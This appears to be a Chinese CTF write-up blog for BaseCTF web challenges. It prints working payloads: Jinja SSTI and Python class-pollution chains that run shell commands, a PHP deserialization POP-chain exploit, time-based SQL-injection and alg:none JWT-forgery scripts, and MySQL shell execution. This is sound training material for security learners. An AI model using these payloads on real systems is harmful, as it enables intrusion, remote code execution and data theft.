这题搜一下其实挺有意思的，应该是从这篇文章进行微调出的题目,[ringzer0 CTF - Jail Escaping PHP](https://blog.dornea.nu/2016/06/20/ringzer0-ctf-jail-escaping-php/),具体应该是对应level4的那个题目

打开查看源码进行base64解密，进入可以查看phpinfo(),得到了php版本是7.4,以及一些disable_functions

直接利用文章构造payload,其外根据php特性，在php小于8的情况下`_`是直接转化成`.`可以利用`[`进行绕过

```bash
?Jail[by.Happy=highlight_file(glob("/f*")[0]);
```

### 复读机

有过滤的，手测一下

`{{` `+` `-` `*` `}}` `"` `:` `\` `/` `__` `.`,接下来就是正常的RCE就行了

```python
BaseCTF{%print(''['_''_cla''ss_''_']['_''_m''ro_''_'][1]['_''_subcl''asses_''_']()[137])%}
```

可以利用`BaseCTF<class 'os._wrap_close'>`

```python
BaseCTF{%print(''['_''_cla''ss_''_']['_''_m''ro_''_'][1]['_''_subcl''asses_''_']()[137]['_''_in''it_''_']['_''_gl''obals_''_']['po''pen']('env')['re''ad']())%}
```

看看环境，已知不能使用`/`,可以切换根目录再读取

```python
BaseCTF{%print(''['_''_cla''ss_''_']['_''_m''ro_''_'][1]['_''_subcl''asses_''_']()[137]['_''_in''it_''_']['_''_gl''obals_''_']['po''pen']('cd $OLDPWD;cat flag')['re''ad']())%}
```

### 滤个不停

这题和ctfshow的web4基本差不多，一开始我以为要从伪协议入手，还是要求的是服务器日志，用的是Nginx，存放在/var/log/nginx/access.log里面，让Datch赋值这个，然后在UA头里写马就行了

![滤个不停](./images/19.webp)

### 玩原神玩的

这题其实还是能研究很多的，我写代码的能力一直挺一般的，这个还是稍微考究一些

```php
<?php
highlight_file(__FILE__);
error_reporting(0);

include 'flag.php';
if (sizeof($_POST['len']) == sizeof($array)) {
 ys_open($_GET['tip']);
} else {
 die("错了！就你还想玩原神？❌❌❌");
}

function ys_open($tip) {
 if ($tip != "我要玩原神") {
  die("我不管，我要玩原神！😭😭😭");
 }
 dumpFlag();
}

function dumpFlag() {
 if (!isset($_POST['m']) || sizeof($_POST['m']) != 2) {
  die("可恶的QQ人！😡😡😡");
 }
 $a = $_POST['m'][0];
 $b = $_POST['m'][1];
 if(empty($a) || empty($b) || $a != "100%" || $b != "love100%" . md5($a)) {
  die("某站崩了？肯定是某忽悠干的！😡😡😡");
 }
 include 'flag.php';
 $flag[] = array();
 for ($ii = 0;$ii < sizeof($array);$ii++) {
  $flag[$ii] = md5(ord($array[$ii]) ^ $ii);
 }

 echo json_encode($flag);
}
```

先看第一层写脚本爆

```python
import requests

url = 'http://challenge.basectf.fun:23955/'

ans = None

for i in range(1, 100):
    payload = {f'len[{j}]': '0' for j in range(i)}
    response = requests.post(url, data=payload)
    print(response.text.splitlines()[-1])
    last_line = response.text.splitlines()[-1]

    if "我不管，我要玩原神！😭😭😭" in last_line:
        print(f'Success with {i} parameters!')
        ans = i
        break
if ans:
    payload_str = '&'.join([f'len[{j}]=0' for j in range(ans)])
    print(payload_str)
```

第二层输入`?tip=我要玩原神`

第三层直接输入需要url编码

```bash
m[0]=100%25&m[1]=love100%2530bd7ce7de206924302499f197c7a966
```

最后一层

1. **已知每个加密字符串 `enc[i]` 是由字符的 ASCII 值和索引 `i` 异或后的结果再进行 `md5` 哈希得到的**。
2. **通过暴力破解的方法**：
   - 对每个加密的哈希值 `enc[i]`，尝试所有可能的字符（ASCII值从0到126）。
   - 计算这些字符与其索引 `i` 异或后的值，并对该值进行 `md5` 哈希。
   - 如果哈希结果与 `enc[i]` 相同，说明找到了正确的字符。
3. **最终结果是解密后的字符串 `flag`**。

```python
from hashlib import md5
enc = [
    "3295c76acbf4caaed33c36b1b5fc2cb1", "26657d5ff9020d2abefe558796b99584",
    "73278a4a86960eeb576a8fd4c9ec6997", "ec8956637a99787bd197eacd77acce5e",
    "e2c420d928d4bf8ce0ff2ec19b371514", "43ec517d68b6edd3015b3edc9a11367b",
    "ea5d2f1c4608232e07d3aa3d998e5135", "c8ffe9a587b126f152ed3d89a146b445",
    "072b030ba126b2f4b2374f342be9ed44", "f457c545a9ded88f18ecee47145a72c0",
    "698d51a19d8a121ce581499d7b701668", "c0c7c76d30bd3dcaefc96f40275bdc0a",
    "9a1158154dfa42caddbd0694a4e9bdc8", "a3c65c2974270fd093ee8a9bf8ae7d0b",
    "b53b3a3d6ab90ce0268229151c9bde11", "072b030ba126b2f4b2374f342be9ed44",
    "7f39f8317fbdb1988ef4c628eba02591", "d67d8ab4f4c10bf22aa353e27879133c",
    "5ef059938ba799aaa845e1c2e8a762bd", "1c383cd30b7c298ab50293adfecb7b18",
    "a5771bce93e200c36f7cd9dfd0e5deaa", "9f61408e3afb633e50cdf1b20de6f466",
    "e369853df766fa44e1ed0ff613f563bd", "e369853df766fa44e1ed0ff613f563bd",
    "6c8349cc7260ae62e3b1396831a8398f", "a0a080f42e6f13b3a2df133f073095dd",
    "b53b3a3d6ab90ce0268229151c9bde11", "a0a080f42e6f13b3a2df133f073095dd",
    "6c8349cc7260ae62e3b1396831a8398f", "069059b7ef840f0c74a814ec9237b6ec",
    "f7177163c833dff4b38fc8d2872f1ec6", "c0c7c76d30bd3dcaefc96f40275bdc0a",
    "c74d97b01eae257e44aa9d5bade97baf", "37693cfc748049e45d87b8c7d8b9aacd",
    "37693cfc748049e45d87b8c7d8b9aacd", "02e74f10e0327ad868d138f2b4fdd6f0",
    "e2c420d928d4bf8ce0ff2ec19b371514", "7cbbc409ec990f19c78c75bd1e06f215",
    "ea5d2f1c4608232e07d3aa3d998e5135", "14bfa6bb14875e45bba028a21ed38046",
    "ad61ab143223efbc24c7d2583be69251", "6ea9ab1baa0efb9e19094440c317e21b",
    "d1fe173d08e959397adf34b1d77e88d7", "d1fe173d08e959397adf34b1d77e88d7",
    "43ec517d68b6edd3015b3edc9a11367b"
]
flag=''
for i in range(45):
    for c in range(127):
        if(md5(str(c^i).encode()).hexdigest()==enc[i]):
            flag+=chr(c)
            break
print(flag)
```

代码自行修改就可以得到flag了

# week4

## web

### flag直接读取不就行了？

```php
<?php
highlight_file('index.php');
# 我把flag藏在一个secret文件夹里面了，所以要学会遍历啊~
error_reporting(0);
$J1ng = $_POST['J'];
$Hong = $_POST['H'];
$Keng = $_GET['K'];
$Wang = $_GET['W'];
$dir = new $Keng($Wang);
foreach($dir as $f) {
    echo($f . '<br>');
}
echo new $J1ng($Hong);
?>
```

读取目录可以利用`DirectoryIterator`进行读取，逐层遍历得到具体位置

```bash
?K=DirectoryIterator&W=../../../secret
```

然后post读取就可以得到flag了，需要看源码

```bash
J=SplFileObject&H=../../../secret/f11444g.php
```

### 圣钥之战1.0

考察python原型链的知识，以前没写过刚好帮我入了门，先上源码

```python
from flask import Flask,request
import json

app = Flask(__name__)

def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

def is_json(data):
    try:
        json.loads(data)
        return True
    except ValueError:
        return False

class cls():
    def __init__(self):
        pass

instance = cls()

@app.route('/', methods=['GET', 'POST'])
def hello_world():
    return open('/static/index.html', encoding="utf-8").read()

@app.route('/read', methods=['GET', 'POST'])
def Read():
    file = open(__file__, encoding="utf-8").read()
    return f"J1ngHong说：你想read flag吗？
那么圣钥之光必将阻止你！
但是小小的源码没事，因为你也读不到flag(乐)
{file}
"

@app.route('/pollute', methods=['GET', 'POST'])
def Pollution():
    if request.is_json:
        merge(json.loads(request.data),instance)
    else:
        return "J1ngHong说：钥匙圣洁无暇，无人可以污染！"
    return "J1ngHong说：圣钥暗淡了一点，你居然污染成功了？"

if __name__ == '__main__':
    app.run(host='0.0.0.0',port=80)
```

原理先按下不表，之后会出一篇文章学习一下原型链，主要是先写题目。大致就是利用merge函数来修改父类的属性

思路是利用/read下的`__file__`进行读取flag，想要利用这个，需要通过/pollute的传参就是污染，用merge对这个进行修改，同时`__file__`变量是一个全局值，就可以用上面写到的`__globals__`函数来获取全局变量并进行修改

![zhan1](./images/20.webp)

注意的是需要添加头，否则不能读取成功`Content-Type: application/json`

之后在/read刷新一下就出flag了，不能理解的看一下代码原理。

![zhan2](./images/21.webp)

### only one sql

```php
<?php
highlight_file(__FILE__);
$sql = $_GET['sql'];
if (preg_match('/select|;|@|\n/i', $sql)) {
    die("你知道的，不可能有sql注入");
}
if (preg_match('/"|\$|`|\\\\/i', $sql)) {
    die("你知道的，不可能有RCE");
}
//flag in ctf.flag
$query = "mysql -u root -p123456 -e \"use ctf;select '没有select，让你执行一句又如何';" . $sql . "\"";
system($query);
```

首先执行`show databases`爆库看看，再执行爆表

![sql1](./images/22.webp)

猜测应该在flag里，执行一下爆列`show columns from flag`

![sql2](./images/23.webp)

猜测在data里面，题目把正常的select给过滤了，提醒了盲注，本人sql其实不算擅长，根据官p来吧，正常的flag格式是B来头，我们可以利用delete和时间盲注进行探测，比如

```bash
?sql=delete from flag where data like 'B%' and sleep(5)
```

`DELETE FROM flag`：从 `flag` 表中删除记录。`WHERE data LIKE 'B%'`：条件为 `data` 字段的值以字母 `B` 开头的记录会被选中。检测是否有B开头的.`SLEEP(5)` 会让数据库等待 5 秒再继续执行。最后写个脚本等慢慢跑出来就行

```python
import requests
import string

char = string.ascii_lowercase + string.digits + '-' + '{}'
flag = ''
for i in range(0, 100):
    for c in char:
        url = f'http://challenge.basectf.fun:28963/?sql=delete%20from%20flag%20where%20data%20like%20%27{flag}{c}%25%27%20and%20sleep(5)'
        try:
            response = requests.get(url, timeout=4)
        except requests.exceptions.Timeout:
            print(flag + c)  # 输出已猜出的 flag 部分
            flag += c  # 将正确的字符加入 flag
            break  # 进入下一个字符的猜测
```

### No JWT

和平常写的jwt有点不太一样

接口需要一个包含角色为 `admin` 的 JWT 令牌才能返回 flag。为了得到 flag，需要伪造一个 JWT 令牌，绕过服务器端的角色检查。

签名验证已被禁用，可以伪造一个 JWT 令牌，其中 `role` 设置为 `admin`。接下来就是构造这个伪造的 JWT 令牌并发送请求到 `/flag` 接口。

```python
import base64
import json
import requests

flag_url = 'http://challenge.basectf.fun:30617/flag'

header = {
    "alg": "none",  # 禁用签名验证
    "typ": "JWT"
}
payload = {
    "sub": "admin",
    "role": "admin",  # 设置为 admin
    "exp": 9999999999  # 过期时间设置在未来
}
# 对 header 和 payload 进行 Base64 编码
header_enc = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip("=")
payload_enc = base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().rstrip("=")

fake_jwt = f"{header_enc}.{payload_enc}."

headers = {
    'Authorization': f'Bearer {fake_jwt}'
}

response = requests.get(flag_url, headers=headers)

# 打印服务器响应
print("服务器响应状态码:", response.status_code)
print("服务器响应内容:", response.text)
```

# Fin

## web

### 1z_php

```php
<?php
highlight_file('index.php');
# 我记得她...好像叫flag.php吧？
$emp=$_GET['e_m.p'];
$try=$_POST['try'];
if($emp!="114514"&&intval($emp,0)===114514)
{
    for ($i=0;$i<strlen($emp);$i++){
        if (ctype_alpha($emp[$i])){
            die("你不是hacker？那请去外场等候！");
        }
    }
    echo "只有真正的hacker才能拿到flag！"."<br>";

    if (preg_match('/.+?HACKER/is',$try)){
        die("你是hacker还敢自报家门呢？");
    }
    if (!stripos($try,'HACKER') === TRUE){
        die("你连自己是hacker都不承认，还想要flag呢？");
    }

    $a=$_GET['a'];
    $b=$_GET['b'];
    $c=$_GET['c'];
    if(stripos($b,'php')!==0){
        die("收手吧hacker，你得不到flag的！");
    }
    echo (new $a($b))->$c();
}
else
{
    die("114514到底是啥意思嘞？。？");
}
# 觉得困难的话就直接把shell拿去用吧，不用谢~
$shell=$_POST['shell'];
eval($shell);
?>
```

第一层对emp进行传值，用小数点就可以绕过，注意php特性

```bash
e[m.p=114514.111
```

第二层非贪婪绕过，可以去看看p神的文章，了解一下原理，[PHP利用PCRE回溯次数限制绕过某些安全限制](https://www.leavesongs.com/PENETRATION/use-pcre-backtrack-limit-to-bypass-restrict.html?page=2#:~:text=PHP%E4%B8%BA%E4%BA%86%E9%98%B2%E6%AD%A2%E6%AD%A3),只需要给HACKER前面加100w个就行了(ps：我没测最小值需要多少，直接量大管饱了)post发包

```python
payload = b'a' * 1000000+ b'HACKER'

print(payload)
```

第三层进行原生类的读取，简要的介绍gpt来写

`SplFileObject` 是 PHP 的一个内置类，继承自 `SplFileInfo`，用于处理文件的读写操作。它提供了许多方法来操作文件，类似于文件处理的面向对象接口。

使用 `SplFileObject` 的常见方法：

- **`fgets()`**: 读取文件的一行。
- **`fwrite()`**: 写入内容到文件。
- **`fgetc()`**: 读取文件的一个字符。

`php://stdin` 是一个 PHP 的流包装器，表示标准输入流。这通常用于从命令行或其他输入流读取数据。

- **`php://stdin`** 允许你读取从标准输入传入的数据，例如，通过命令行管道传递的数据。

`fgets()` 是 `SplFileObject` 提供的一个方法，用于从文件中读取一行。结合 `php://stdin`，它可以读取从标准输入传入的数据。

```bash
a=SplFileObject&b=php://stdin&c=fgets
```

最后在post后面执行`system('cat flag.php');`就可以得到flag，看源码

### ez_php

```php
<?php
highlight_file(__file__);
function substrstr($data)
{
    $start = mb_strpos($data, "[");
    $end = mb_strpos($data, "]");
    return mb_substr($data, $start + 1, $end - 1 - $start);
}

class Hacker{
    public $start;
    public $end;
    public $username="hacker";
    public function __construct($start){
        $this->start=$start;
    }
    public function __wakeup(){
        $this->username="hacker";
        $this->end = $this->start;
    }

    public function __destruct(){
        if(!preg_match('/ctfer/i',$this->username)){
            echo 'Hacker！';
        }
    }
}

class C{
    public $c;
    public function __toString(){
        $this->c->c();
        return "C";
    }
}

class T{
    public $t;
    public function __call($name,$args){
        echo $this->t->t;
    }
}
class F{
    public $f;
    public function __get($name){
        return isset($this->f->f);
    }

}
class E{
    public $e;
    public function __isset($name){
        ($this->e)();
    }

}
class R{
    public $r;

    public function __invoke(){
        eval($this->r);
    }
}

if(isset($_GET['ez_ser.from_you'])){
    $ctf = new Hacker('{{{'.$_GET['ez_ser.from_you'].'}}}');
    if(preg_match("/\[|\]/i", $_GET['substr'])){
        die("NONONO!!!");
    }
    $pre = isset($_GET['substr'])?$_GET['substr']:"substr";
    $ser_ctf = substrstr($pre."[".serialize($ctf)."]");
    $a = unserialize($ser_ctf);
    throw new Exception("杂鱼~杂鱼~");
}
```

晨曦✌出的太狠了，简单的先分析一下pop链，一下是依次触发的情况

```bash
Hacker::__destruct => C::__toString => T::__call => F::__get => E::__isset => R::__invoke
```

接着考虑绕过__wakeup,使用&进行引用就可以绕过

需要注意的是由于最后有`throw new Exception("杂鱼~杂鱼~");`让__destruct不能正常触发，需要使用gc回收机制，参考[GC回收机制](https://xz.aliyun.com/t/11843?time__1311=Cq0xuD0DnD203GNem%3DDRDj2QDgGuQ7TQ4D&u_atoken=0114403acb8b70492b4c518ca47812ae&u_asig=1a0c380917263902773186410e0107),

exp

```php
<?php

class Hacker{
    public $start;
    public $end;
    public $username="hacker";
    public function __wakeup(){
        $this->username="hacker";
        $this->end = $this->start;
    }

    public function __destruct(){
        if(!preg_match('/ctfer/i',$this->username)){
            echo 'Hacker！';
        }
    }
}

class C{
    public $c;
    public function __toString(){
        $this->c->c();
        return "C";
    }
}

class T{
    public $t;
    public function __call($name,$args){
        echo $this->t->t;
    }
}
class F{
    public $f;
    public function __get($name){
        return isset($this->f->f);
    }

}
class E{
    public $e;
    public function __isset($name){
        ($this->e)();
    }

}
class R{
    public $r;

    public function __invoke(){
        eval($this->r);
    }
}
$exp=new Hacker();
$exp->end=&$exp->username;
$exp->start=new C;
$exp->start->c=new T;
$exp->start->c->t=new F;
$exp->start->c->t->f=new E;
$exp->start->c->t->f->e=new R;
$exp->start->c->t->f->e->r="system('ls');";
$orange=array('1'=>$exp,'2'=>null);
echo serialize($orange);
```

得到的答案需要在本地测试一下前面的内容

![ez](./images/24.webp)

然后前面的需要进行字符串逃逸，这里不再赘婿，可以看我[文章](https://0ran9ewww.github.io/2024/08/28/nepctf/nepctf2024/#PHP-MASTER),

![ez-1](./images/25.webp)

测出长度是

```bash
?substr=%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%9f
&ez[ser.from_you=a:2:{i:1;O:6:"Hacker":3:{s:5:"start";O:1:"C":1:{s:1:"c";O:1:"T":1:{s:1:"t";O:1:"F":1:{s:1:"f";O:1:"E":1:{s:1:"e";O:1:"R":1:{s:1:"r";s:15:"system('ls /');";}}}}}s:3:"end";s:6:"hacker";s:8:"username";R:9;}i:1;N;}
```

```bash
?substr=%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%f0abc%9f
&ez[ser.from_you=a:2:{i:1;O:6:"Hacker":3:{s:5:"start";O:1:"C":1:{s:1:"c";O:1:"T":1:{s:1:"t";O:1:"F":1:{s:1:"f";O:1:"E":1:{s:1:"e";O:1:"R":1:{s:1:"r";s:20:"system('cat /flag');";}}}}}s:3:"end";s:6:"hacker";s:8:"username";R:9;}i:1;N;}
```

cx师傅又让我学到了

### Jinja Mark

在/flag里面可以fuzz一下得到提示,不确定这个是动态还是静态的，最好自己bp跑一下

```bash
lucky_number=5346
```

```python
BLACKLIST_IN_index = ['{','}']
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
@app.route('/magic',methods=['POST', 'GET'])
def pollute():
    if request.method == 'POST':
        if request.is_json:
            merge(json.loads(request.data), instance)
            return "这个魔术还行吧"
        else:
            return "我要json的魔术"
    return "记得用POST方法把魔术交上来"
```

得到了提示，index禁用了花括号，然后这是一个python原生类的题目~暂时没思路了，是要通过原生类进行ssti，还是通过这个进行简单的花括号绕过呢

续言：没错就是进行简单的花括号绕过，用其他代替就好了`jinja_env` 配置了 Jinja2 的模板引擎环境，通过修改 `variable_start_string` 和 `variable_end_string` 来控制模板变量的起始和结束符号。只是我知识面比较窄而已，利用post发包

```json
{
    "__init__": {
        "__globals__": {
            "app": {
                "jinja_env": {
                    "variable_start_string": "<<",
                    "variable_end_string": ">>"
                }
            }
        }
    }
}
```

```bash
Content-Type: application/json
```

最后直接在对应的界面进行简单的ssti注入就行了

```bash
<<"".__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']('cat flag').read()>>
```

### Back to the future

一时间没想起来怎么写，在nss刷题的时候突然就想起来了，默认去看一下robots.txt，通常不要扫描的都在这里，提醒的是.git然后用githacker这个工具进行恢复，利用git reset –hard 第二个恢复flag

续：有师傅和我说githack不能直接得到，我用的是gitdumper下来再用githacker的，也可以按这么来。

### RCE or Sql Inject

```php
<?php
highlight_file(__FILE__);
$sql = $_GET['sql'];
if (preg_match('/se|ec|;|@|del|into|outfile/i', $sql)) {
    die("你知道的，不可能有sql注入");
}
if (preg_match('/"|\$|`|\\\\/i', $sql)) {
    die("你知道的，不可能有RCE");
}
$query = "mysql -u root -p123456 -e \"use ctf;select 'ctfer! You can\\'t succeed this time! hahaha'; -- " . $sql . "\"";
system($query); ctfer! You can't succeed this time! hahaha ctfer! You can't succeed this time! hahaha
```

学习学习吧，给的hint告诉了这题其实已经是rce的题目了

R! C! E! mysql远程连接和命令行操作是不是有些区别呢 输个问号看看?

本地mysql连接输入?看看有一行可以注意到（我在物理机测试上并没有，可能是版本问题，之后会在vps上测一下）

```mysql
system (\!) Execute a system shell command.
```

那么就是使用system或者`\!`执行一个system shell命令

```bash
?sql=%0asystem env
```

冷知识＋1

### Sql Inject or RCE

```bash
<?php
highlight_file(__FILE__);
$sql = $_GET['sql'];
if (preg_match('/se|ec|st|;|@|delete|into|outfile/i', $sql)) {
    die("你知道的，不可能有sql注入");
}
if (preg_match('/"|\$|`|\\\\/i', $sql)) {
    die("你知道的，不可能有RCE");
}
$query = "mysql -u root -p123456 -e \"use ctf;select 'ctfer! You can\\'t succeed this time! hahaha'; -- " . $sql . "\"";
system($query); ctfer! You can't succeed this time! hahaha ctfer! You can't succeed this time! hahaha
```

在上一题的基础上过滤了system，并且把过滤的del变成了delete，所以可以考虑从del这方面入手。

`DELIMITER` 是一个用于改变 SQL 语句结束符的命令，通常用于定义存储过程、触发器或函数时，因为这些语句内部会使用 `;`，而 `;` 也是 MySQL 默认的语句结束符。简单的说可以把DELIMITER当作；，但是我们可以自定义这个。

handler是MySQL特有的，可以逐行浏览某个表中的数据，格式：

打开表：HANDLER 表名 OPEN ;

查看数据： HANDLER 表名 READ next;

关闭表： HANDLER 表名 READ CLOSE；

```bash
?sql=%0adelimiter orange%0a handler flag openorange%0ahandler flag read next
```

实际执行的是

```sql
delimiter orange
handler flag openorange
handler flag read next
```

### Lucky Number

```python
from flask import Flask,request,render_template_string,render_template
from jinja2 import Template
import json
import heaven
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class cls():
    def __init__(self):
        pass

instance = cls()

BLACKLIST_IN_index = ['{','}']
def is_json(data):
    try:
        json.loads(data)
        return True
    except ValueError:
        return False

@app.route('/m4G1c',methods=['POST', 'GET'])
def pollute():
    if request.method == 'POST':
        if request.is_json:
            merge(json.loads(request.data), instance)
            result = heaven.create()
            message = result["message"]
            return "这个魔术还行吧
" + message
        else:
            return "我要json的魔术"
    return "记得用POST方法把魔术交上来"

#heaven.py

def create(kon="Kon", pure="Pure", *, confirm=False):
    if confirm and "lucky_number" not in create.__kwdefaults__:
        return {"message": "嗯嗯，我已经知道你要创造东西了，但是你怎么不告诉我要创造什么？", "lucky_number": "nope"}
    if confirm and "lucky_number" in create.__kwdefaults__:
        return {"message": "这是你的lucky_number，请拿好，去/check下检查一下吧", "lucky_number": create.__kwdefaults__["lucky_number"]}

    return {"message": "你有什么想创造的吗？", "lucky_number": "nope"}
```

也是一道原生类的题目orz

从已知的代码进行分析，在heaven.py里有create函数的`__kwdefaults__`,同时还需要confirm是true.涉及动态加载模块或处理模块之间的依赖时,需要`sys.modules` 来访问已经加载的模块.回到代码中并没有导入sys模组，这时可以利用python的内置函数`__spec__`.包含了关于类加载时的信息，定义在Lib/importlib/_bootstrap.py的类ModuleSpec，所以可以直接采用<模块名>.**spec**.**init**.**globals**[‘sys’]获取到sys模块，此处就可以使用json模块获取.(以上跟着官p学的，我还没学这么多orz)

```markdown
Content-Type: application/json
```

```json
{
    "__init__": {
        "__globals__": {
            "json":{
                "__spec__":{
                    "__init__" : {
                        "__globals__" : {
                            "sys" : {
                                "modules" : {
                                    "heaven" : {
                                        "create" : {
                                              "__kwdefaults__" : {
                                              "confirm" : true,
                                              "lucky_number" : "5346"
                                             }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }
}
```

然后会变成`快去/ssSstTti1注入吧`

然后就是普通的无过滤的ssti注入

```bash
{{"".__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']('cat flag').read()}}
```

### Just Readme

官p给的是[ambionics/cnext-exploitsCNEXT 的漏洞(CVE-2024-2961)](https://github.com/ambionics/cnext-exploits)
